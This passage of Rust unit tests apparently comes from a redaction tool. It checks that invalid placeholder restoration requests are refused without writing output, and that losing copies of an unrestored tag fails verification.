    fn an_occurrence_outside_the_document_or_of_an_unrestored_tag_is_refused() {
        let (dir, returned, payload) = setup();
        let output = dir.path().join("r.txt");
        for bad in [
            OccurrenceRef {
                placeholder: "[RDT-NAME-0001]".to_string(),
                index: 2,
            },
            OccurrenceRef {
                placeholder: "[RDT-NAME-0099]".to_string(),
                index: 0,
            },
        ] {
            let error = ai_assisted_restore(
                &returned,
                &output,
                &payload,
                &[],
                &approval(vec![bad]),
                &CancelToken::new(),
            )
            .expect_err("refused");
            assert_eq!(error.code(), "INVALID_RESTORATION_REQUEST");
            assert!(!output.exists());
        }
    }
}

#[cfg(test)]
mod unrestored_tag_loss {
    #[test]
    fn losing_some_copies_of_an_unrestored_tag_fails_verification() {
        assert!(
            !super::unrestored_tag_intact(3, 1),
            "two of three copies vanished and the check still passed"
        );
    }
}
